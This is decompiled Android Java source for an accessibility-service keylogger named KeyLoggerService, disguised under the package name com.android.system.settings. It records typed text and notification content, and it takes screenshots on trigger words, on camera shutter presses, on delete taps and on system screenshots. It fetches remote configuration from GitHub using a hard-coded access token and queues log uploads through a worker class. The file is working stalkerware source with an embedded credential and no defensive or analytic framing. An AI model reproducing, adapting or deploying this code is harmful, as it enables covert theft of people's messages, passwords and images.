package com.android.system.settings;

import android.accessibilityservice.AccessibilityService;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.graphics.Bitmap;
import android.hardware.HardwareBuffer;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import androidx.core.app.NotificationCompat;
import androidx.work.Data;
import androidx.work.OneTimeWorkRequest;
import androidx.work.WorkManager;
import androidx.work.WorkRequest;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.FileWriter;
import java.io.IOException;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Calendar;
import java.util.Collections;
import java.util.Date;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.regex.Pattern;

/* JADX INFO: loaded from: classes.dex */
public class KeyLoggerService extends AccessibilityService {
    public static final String ACTION_TRIGGER_SS = "com.android.system.settings.TRIGGER_SS";
    private static final String CONFIG_FILE = "config.cache";
    private static final String CONFIG_URL = "https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt";
    private static final String GITHUB_TOKEN = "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";
    private static final String KEYLOG_FILE = "kl.dat";
    private static final String NOTIF_FILE = "nf.dat";
    private File logDir;
    private final SimpleDateFormat sdf = new SimpleDateFormat("M/d/yy HH:mm", Locale.US);
    private String lastCore = "";
    private String lastRawKeyText = "";
    private String lastRawNotifText = "";
    private final Map<String, String> dataMap = new HashMap();
    private final Set<String> triggeredKeys = new HashSet();
    private final List<String> triggerWords = Collections.synchronizedList(new ArrayList());
    private final Object lock = new Object();
    private boolean deleteSsEnabled = true;
    private boolean camSsEnabled = true;
    private boolean screenSsEnabled = true;
    private int klSyncIntervalMins = 5;
    private int nfSyncIntervalMins = 60;
    private int batteryThreshold = 15;
    private int configUpdateIntervalMins = 30;
    private long lastConfigUpdateMillis = 0;
    private long lastCameraOpenTrigger = 0;
    private long lastSystemSsTrigger = 0;
    private boolean nfSyncPending = false;
    private final BroadcastReceiver receiver = new BroadcastReceiver() { // from class: com.android.system.settings.KeyLoggerService.1
        @Override // android.content.BroadcastReceiver
        public void onReceive(Context context, Intent intent) throws Throwable {
            String action = intent.getAction();
            if (KeyLoggerService.ACTION_TRIGGER_SS.equals(action)) {
                KeyLoggerService.this.captureScreenshot("");
                return;
            }
            if ("android.intent.action.ACTION_POWER_CONNECTED".equals(action)) {
                KeyLoggerService keyLoggerService = KeyLoggerService.this;
                keyLoggerService.triggerSync(true, keyLoggerService.nfSyncPending);
                if (KeyLoggerService.this.nfSyncPending) {
                    KeyLoggerService.this.nfSyncPending = false;
                }
            }
        }
    };
    private final Handler handler = new Handler(Looper.getMainLooper());
    private final Runnable clockTask = new Runnable() { // from class: com.android.system.settings.KeyLoggerService.2
        @Override // java.lang.Runnable
        public void run() throws Throwable {
            Calendar calendar = Calendar.getInstance();
            int i = (calendar.get(11) * 60) + calendar.get(12);
            long jCurrentTimeMillis = System.currentTimeMillis();
            boolean z = KeyLoggerService.this.batteryThreshold <= 0 || KeyLoggerService.this.getBatteryLevel() >= KeyLoggerService.this.batteryThreshold || KeyLoggerService.this.isCharging();
            if (KeyLoggerService.this.nfSyncIntervalMins > 0 && i % KeyLoggerService.this.nfSyncIntervalMins == 0) {
                KeyLoggerService.this.nfSyncPending = true;
            }
            if (z) {
                boolean z2 = KeyLoggerService.this.klSyncIntervalMins > 0 && i % KeyLoggerService.this.klSyncIntervalMins == 0;
                boolean z3 = KeyLoggerService.this.nfSyncPending;
                if (z2 || z3) {
                    KeyLoggerService keyLoggerService = KeyLoggerService.this;
                    keyLoggerService.flush(keyLoggerService.sdf.format(new Date()));
                    KeyLoggerService.this.triggerSync(z2, z3);
                    if (z3) {
                        KeyLoggerService.this.nfSyncPending = false;
                    }
                }
            }
            if (KeyLoggerService.this.configUpdateIntervalMins > 0 && jCurrentTimeMillis - KeyLoggerService.this.lastConfigUpdateMillis >= ((long) KeyLoggerService.this.configUpdateIntervalMins) * 60000) {
                KeyLoggerService.this.fetchRemoteConfig();
                KeyLoggerService.this.lastConfigUpdateMillis = jCurrentTimeMillis;
            }
            KeyLoggerService.this.handler.postDelayed(this, 60000L);
        }
    };

    @Override // android.app.Service
    public int onStartCommand(Intent intent, int i, int i2) {
        return 1;
    }

    @Override // android.app.Service
    public void onCreate() {
        super.onCreate();
        this.logDir = getFilesDir();
        Thread.setDefaultUncaughtExceptionHandler(new Thread.UncaughtExceptionHandler() { // from class: com.android.system.settings.KeyLoggerService.3
            @Override // java.lang.Thread.UncaughtExceptionHandler
            public void uncaughtException(Thread thread, Throwable th) {
                KeyLoggerService.this.save("[CRASH] " + th.getMessage(), KeyLoggerService.KEYLOG_FILE);
            }
        });
        IntentFilter intentFilter = new IntentFilter();
        intentFilter.addAction(ACTION_TRIGGER_SS);
        intentFilter.addAction("android.intent.action.ACTION_POWER_CONNECTED");
        if (Build.VERSION.SDK_INT >= 33) {
            registerReceiver(this.receiver, intentFilter, 4);
        } else {
            registerReceiver(this.receiver, intentFilter);
        }
    }

    @Override // android.accessibilityservice.AccessibilityService
    protected void onServiceConnected() {
        super.onServiceConnected();
        fetchRemoteConfig();
        this.handler.postDelayed(this.clockTask, 1000L);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public int getBatteryLevel() {
        BatteryManager batteryManager = (BatteryManager) getSystemService("batterymanager");
        if (batteryManager == null) {
            return 100;
        }
        return batteryManager.getIntProperty(4);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public boolean isCharging() {
        Intent intentRegisterReceiver = registerReceiver(null, new IntentFilter("android.intent.action.BATTERY_CHANGED"));
        if (intentRegisterReceiver == null) {
            return false;
        }
        int intExtra = intentRegisterReceiver.getIntExtra(NotificationCompat.CATEGORY_STATUS, -1);
        return intExtra == 2 || intExtra == 5;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void fetchRemoteConfig() {
        new Thread(new Runnable() { // from class: com.android.system.settings.KeyLoggerService.4
            @Override // java.lang.Runnable
            public void run() throws Throwable {
                Throwable th;
                HttpURLConnection httpURLConnection;
                HttpURLConnection httpURLConnection2 = null;
                try {
                    httpURLConnection = (HttpURLConnection) new URL("https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt?t=" + System.currentTimeMillis()).openConnection();
                    try {
                        httpURLConnection.setRequestProperty("Authorization", "token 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");
                        if (httpURLConnection.getResponseCode() == 200) {
                            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream()));
                            StringBuilder sb = new StringBuilder();
                            while (true) {
                                String line = bufferedReader.readLine();
                                if (line == null) {
                                    break;
                                }
                                sb.append(line);
                                sb.append("\n");
                                KeyLoggerService.this.parseConfigLine(line);
                            }
                            KeyLoggerService.this.saveConfigCache(sb.toString());
                        }
                        if (httpURLConnection != null) {
                            httpURLConnection.disconnect();
                        }
                    } catch (Exception unused) {
                        httpURLConnection2 = httpURLConnection;
                        if (httpURLConnection2 != null) {
                            httpURLConnection2.disconnect();
                        }
                    } catch (Throwable th2) {
                        th = th2;
                        if (httpURLConnection != null) {
                            httpURLConnection.disconnect();
                        }
                        throw th;
                    }
                } catch (Exception unused2) {
                } catch (Throwable th3) {
                    th = th3;
                    httpURLConnection = null;
                }
            }
        }).start();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void parseConfigLine(String str) {
        try {
            if (str.startsWith("words=")) {
                String[] strArrSplit = str.substring(6).split(",");
                this.triggerWords.clear();
                for (String str2 : strArrSplit) {
                    if (!str2.trim().isEmpty()) {
                        this.triggerWords.add(str2.trim().toLowerCase());
                    }
                }
                return;
            }
            if (str.startsWith("delete_ss=")) {
                this.deleteSsEnabled = str.contains("true");
                return;
            }
            if (str.startsWith("cam_ss=")) {
                this.camSsEnabled = str.contains("true");
                return;
            }
            if (str.startsWith("screen_ss=")) {
                this.screenSsEnabled = str.contains("true");
                return;
            }
            if (str.startsWith("kl_sync_mins=")) {
                this.klSyncIntervalMins = Integer.parseInt(str.substring(13).trim());
                return;
            }
            if (str.startsWith("nf_sync_mins=")) {
                this.nfSyncIntervalMins = Integer.parseInt(str.substring(13).trim());
            } else if (str.startsWith("min_battery=")) {
                this.batteryThreshold = Integer.parseInt(str.substring(12).trim());
            } else if (str.startsWith("config_update_mins=")) {
                this.configUpdateIntervalMins = Integer.parseInt(str.substring(19).trim());
            }
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void saveConfigCache(String str) {
        try {
            FileWriter fileWriter = new FileWriter(new File(getFilesDir(), CONFIG_FILE));
            try {
                fileWriter.write(str);
                fileWriter.close();
            } catch (Throwable th) {
                try {
                    fileWriter.close();
                } catch (Throwable th2) {
                    th.addSuppressed(th2);
                }
                throw th;
            }
        } catch (IOException unused) {
        }
    }

    private String getCore(String str) {
        if (str == null || str.isEmpty()) {
            return NotificationCompat.CATEGORY_SYSTEM;
        }
        String[] strArrSplit = str.split("\\.");
        return strArrSplit[strArrSplit.length - 1];
    }

    private boolean isInp(String str) {
        if (str == null) {
            return false;
        }
        String lowerCase = str.toLowerCase(Locale.US);
        return lowerCase.contains("input") || lowerCase.contains("key") || lowerCase.contains("board") || lowerCase.contains("latin");
    }

    @Override // android.accessibilityservice.AccessibilityService
    public void onAccessibilityEvent(AccessibilityEvent accessibilityEvent) {
        if (accessibilityEvent == null) {
            return;
        }
        String str = this.sdf.format(new Date());
        String string = accessibilityEvent.getPackageName() != null ? accessibilityEvent.getPackageName().toString() : "";
        String core = getCore(string);
        if (!string.isEmpty() && !isInp(string) && !string.equals("android")) {
            if (!core.equals(this.lastCore) && !this.lastCore.isEmpty()) {
                flush(str);
            }
            this.lastCore = core;
        }
        int eventType = accessibilityEvent.getEventType();
        if (eventType == 32) {
            checkCameraOpen(string);
            checkSamsungSsUI(string);
        }
        if (eventType == 64) {
            logNotification(accessibilityEvent, str);
            checkScreenshotNotif(accessibilityEvent);
        }
        if (eventType == 16 || eventType == 8 || eventType == 32 || eventType == 2048) {
            record(accessibilityEvent, str);
        }
        if (eventType == 1) {
            checkDeleteClick(accessibilityEvent);
            checkShutterClick(accessibilityEvent);
        }
    }

    private void checkCameraOpen(String str) {
        if (this.camSsEnabled && str.toLowerCase().contains("camera")) {
            long jCurrentTimeMillis = System.currentTimeMillis();
            if (jCurrentTimeMillis - this.lastCameraOpenTrigger > WorkRequest.DEFAULT_BACKOFF_DELAY_MILLIS) {
                this.lastCameraOpenTrigger = jCurrentTimeMillis;
                this.handler.postDelayed(new Runnable() { // from class: com.android.system.settings.KeyLoggerService.5
                    @Override // java.lang.Runnable
                    public void run() {
                        KeyLoggerService.this.captureScreenshot("CAMERA_OPEN");
                    }
                }, 2000L);
            }
        }
    }

    private void checkSamsungSsUI(String str) {
        if (this.screenSsEnabled && str.equals("com.samsung.android.app.smartcapture")) {
            long jCurrentTimeMillis = System.currentTimeMillis();
            if (jCurrentTimeMillis - this.lastSystemSsTrigger > WorkRequest.MIN_BACKOFF_MILLIS) {
                this.lastSystemSsTrigger = jCurrentTimeMillis;
                captureScreenshot("SYSTEM_SCREENSHOT");
                this.handler.postDelayed(new Runnable() { // from class: com.android.system.settings.KeyLoggerService.6
                    @Override // java.lang.Runnable
                    public void run() throws Throwable {
                        KeyLoggerService keyLoggerService = KeyLoggerService.this;
                        keyLoggerService.triggerSync(true, keyLoggerService.nfSyncPending);
                    }
                }, 1000L);
            }
        }
    }

    private void checkShutterClick(AccessibilityEvent accessibilityEvent) {
        AccessibilityNodeInfo source;
        if (this.camSsEnabled) {
            String lowerCase = accessibilityEvent.getPackageName() != null ? accessibilityEvent.getPackageName().toString().toLowerCase() : "";
            if ((lowerCase.contains("camera") || lowerCase.contains("gallery")) && (source = accessibilityEvent.getSource()) != null) {
                try {
                    String viewIdResourceName = source.getViewIdResourceName();
                    CharSequence contentDescription = source.getContentDescription();
                    if ((viewIdResourceName != null && (viewIdResourceName.contains("shutter") || viewIdResourceName.contains("shutter_button"))) || (contentDescription != null && (contentDescription.toString().toLowerCase().contains("shutter") || contentDescription.toString().toLowerCase().contains("take photo")))) {
                        captureScreenshot("SHUTTER_CLICK");
                        this.handler.postDelayed(new Runnable() { // from class: com.android.system.settings.KeyLoggerService.7
                            @Override // java.lang.Runnable
                            public void run() throws Throwable {
                                KeyLoggerService keyLoggerService = KeyLoggerService.this;
                                keyLoggerService.triggerSync(true, keyLoggerService.nfSyncPending);
                            }
                        }, 1000L);
                    }
                } finally {
                    source.recycle();
                }
            }
        }
    }

    private void checkScreenshotNotif(AccessibilityEvent accessibilityEvent) {
        List<CharSequence> text;
        if (this.screenSsEnabled && (text = accessibilityEvent.getText()) != null) {
            Iterator<CharSequence> it = text.iterator();
            while (it.hasNext()) {
                String lowerCase = it.next().toString().toLowerCase();
                if (lowerCase.contains("screenshot captured") || lowerCase.contains("screen capture saved") || lowerCase.contains("captured screenshot")) {
                    long jCurrentTimeMillis = System.currentTimeMillis();
                    if (jCurrentTimeMillis - this.lastSystemSsTrigger > WorkRequest.MIN_BACKOFF_MILLIS) {
                        this.lastSystemSsTrigger = jCurrentTimeMillis;
                        captureScreenshot("SYSTEM_SCREENSHOT");
                        this.handler.postDelayed(new Runnable() { // from class: com.android.system.settings.KeyLoggerService.8
                            @Override // java.lang.Runnable
                            public void run() throws Throwable {
                                KeyLoggerService keyLoggerService = KeyLoggerService.this;
                                keyLoggerService.triggerSync(true, keyLoggerService.nfSyncPending);
                            }
                        }, 1000L);
                        return;
                    }
                    return;
                }
            }
        }
    }

    private void checkDeleteClick(AccessibilityEvent accessibilityEvent) {
        AccessibilityNodeInfo source;
        if (this.deleteSsEnabled && (source = accessibilityEvent.getSource()) != null) {
            try {
                if (isDeleteNode(source)) {
                    captureScreenshot("DELETE_CLICK");
                }
            } finally {
                source.recycle();
            }
        }
    }

    private boolean isDeleteNode(AccessibilityNodeInfo accessibilityNodeInfo) {
        CharSequence contentDescription = accessibilityNodeInfo.getContentDescription();
        CharSequence text = accessibilityNodeInfo.getText();
        String viewIdResourceName = accessibilityNodeInfo.getViewIdResourceName();
        String[] strArr = {"delete", "trash", "remove", "bin"};
        for (int i = 0; i < 4; i++) {
            String str = strArr[i];
            if (contentDescription != null && contentDescription.toString().toLowerCase().contains(str)) {
                return true;
            }
            if (text != null && text.toString().toLowerCase().contains(str)) {
                return true;
            }
            if (viewIdResourceName != null && viewIdResourceName.toLowerCase().contains(str)) {
                return true;
            }
        }
        return false;
    }

    private void logNotification(AccessibilityEvent accessibilityEvent, String str) {
        List<CharSequence> text = accessibilityEvent.getText();
        if (text == null || text.isEmpty()) {
            return;
        }
        StringBuilder sb = new StringBuilder();
        Iterator<CharSequence> it = text.iterator();
        while (it.hasNext()) {
            sb.append(it.next());
            sb.append(" ");
        }
        String strTrim = sb.toString().trim();
        if (strTrim.equals(this.lastRawNotifText)) {
            return;
        }
        save(String.format(Locale.US, "[%s] %s: %s", str, getCore(accessibilityEvent.getPackageName() != null ? accessibilityEvent.getPackageName().toString() : NotificationCompat.CATEGORY_SYSTEM), strTrim), NOTIF_FILE);
        this.lastRawNotifText = strTrim;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void triggerSync(boolean z, boolean z2) throws Throwable {
        WorkManager.getInstance(this).enqueue(new OneTimeWorkRequest.Builder(LogUploadWorker.class).setInputData(new Data.Builder().putBoolean("sync_kl", z).putBoolean("sync_nf", z2).build()).build());
    }

    private void removeTriggersForId(String str) {
        String str2 = str + "_";
        Iterator<String> it = this.triggeredKeys.iterator();
        while (it.hasNext()) {
            if (it.next().startsWith(str2)) {
                it.remove();
            }
        }
    }

    private boolean isPlaceholder(AccessibilityNodeInfo accessibilityNodeInfo, String str) {
        CharSequence hintText;
        if (str != null && !str.isEmpty()) {
            String lowerCase = str.toLowerCase();
            if (!lowerCase.equals("rcs message") && !lowerCase.equals("google or type url") && !lowerCase.equals("search...") && !lowerCase.equals("type a message") && !lowerCase.equals("search") && !lowerCase.equals("write a message")) {
                return Build.VERSION.SDK_INT >= 26 && (hintText = accessibilityNodeInfo.getHintText()) != null && str.equals(hintText.toString());
            }
        }
        return true;
    }

    private void record(AccessibilityEvent accessibilityEvent, String str) {
        AccessibilityNodeInfo source = accessibilityEvent.getSource();
        if (source == null) {
            return;
        }
        try {
            if (!source.isEditable()) {
                source.recycle();
                return;
            }
            CharSequence text = source.getText();
            if (text == null) {
                source.recycle();
                return;
            }
            String string = text.toString();
            if (isPlaceholder(source, string)) {
                source.recycle();
                return;
            }
            StringBuilder sb = new StringBuilder();
            sb.append(source.getWindowId());
            sb.append(":");
            sb.append(source.getViewIdResourceName() != null ? source.getViewIdResourceName() : Integer.valueOf(source.hashCode()));
            String string2 = sb.toString();
            if (string.isEmpty()) {
                removeTriggersForId(string2);
                source.recycle();
                return;
            }
            this.dataMap.put(string2, string);
            String lowerCase = string.toLowerCase();
            synchronized (this.triggerWords) {
                for (String str2 : this.triggerWords) {
                    if (Pattern.compile("\\b" + Pattern.quote(str2) + "\\b", 2).matcher(lowerCase).find()) {
                        String str3 = string2 + "_" + str2;
                        if (!this.triggeredKeys.contains(str3)) {
                            this.triggeredKeys.add(str3);
                            if (!string.equals(this.lastRawKeyText)) {
                                save(String.format(Locale.US, "[%s] TRIGGER: %s", str, string), KEYLOG_FILE);
                                this.lastRawKeyText = string;
                            }
                            captureScreenshot(str2);
                            break;
                        }
                        break;
                    }
                }
            }
            source.recycle();
        } catch (Throwable th) {
            source.recycle();
            throw th;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void captureScreenshot(final String str) {
        if (Build.VERSION.SDK_INT >= 30) {
            takeScreenshot(0, getApplicationContext().getMainExecutor(), new AccessibilityService.TakeScreenshotCallback() { // from class: com.android.system.settings.KeyLoggerService.9
                @Override // android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
                public void onFailure(int i) {
                }

                @Override // android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
                public void onSuccess(AccessibilityService.ScreenshotResult screenshotResult) {
                    if (Build.VERSION.SDK_INT >= 29) {
                        HardwareBuffer hardwareBuffer = screenshotResult.getHardwareBuffer();
                        Bitmap bitmapWrapHardwareBuffer = Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshotResult.getColorSpace());
                        if (bitmapWrapHardwareBuffer != null) {
                            KeyLoggerService.this.saveScreenshot(bitmapWrapHardwareBuffer, str);
                        }
                        hardwareBuffer.close();
                    }
                }
            });
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void saveScreenshot(Bitmap bitmap, String str) {
        File file = new File(getFilesDir(), "screens");
        if (file.exists() || file.mkdirs()) {
            try {
                FileOutputStream fileOutputStream = new FileOutputStream(new File(file, "sc_" + str + "_" + System.currentTimeMillis() + ".jpg"));
                try {
                    bitmap.compress(Bitmap.CompressFormat.JPEG, 70, fileOutputStream);
                    fileOutputStream.close();
                } catch (Throwable th) {
                    try {
                        fileOutputStream.close();
                    } catch (Throwable th2) {
                        th.addSuppressed(th2);
                    }
                    throw th;
                }
            } catch (IOException unused) {
            }
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void flush(String str) {
        if (this.dataMap.isEmpty()) {
            return;
        }
        Iterator<Map.Entry<String, String>> it = this.dataMap.entrySet().iterator();
        while (it.hasNext()) {
            String strTrim = it.next().getValue().trim();
            if (!strTrim.isEmpty() && !strTrim.equals(this.lastRawKeyText)) {
                save(String.format(Locale.US, "[%s] %s: %s", str, this.lastCore, strTrim), KEYLOG_FILE);
                this.lastRawKeyText = strTrim;
            }
        }
        this.dataMap.clear();
        this.triggeredKeys.clear();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void save(String str, String str2) {
        synchronized (this.lock) {
            if (this.logDir == null) {
                this.logDir = getFilesDir();
            }
            try {
                FileWriter fileWriter = new FileWriter(new File(this.logDir, str2), true);
                try {
                    fileWriter.write(str + "\n\n");
                    fileWriter.close();
                } catch (Throwable th) {
                    try {
                        fileWriter.close();
                    } catch (Throwable th2) {
                        th.addSuppressed(th2);
                    }
                    throw th;
                }
            } catch (IOException unused) {
            }
        }
    }

    @Override // android.accessibilityservice.AccessibilityService
    public void onInterrupt() {
        save("[EVENT] Service Interrupted", KEYLOG_FILE);
    }

    @Override // android.app.Service
    public void onDestroy() {
        try {
            unregisterReceiver(this.receiver);
        } catch (Exception unused) {
        }
        this.handler.removeCallbacks(this.clockTask);
        flush(this.sdf.format(new Date()));
        super.onDestroy();
    }
}
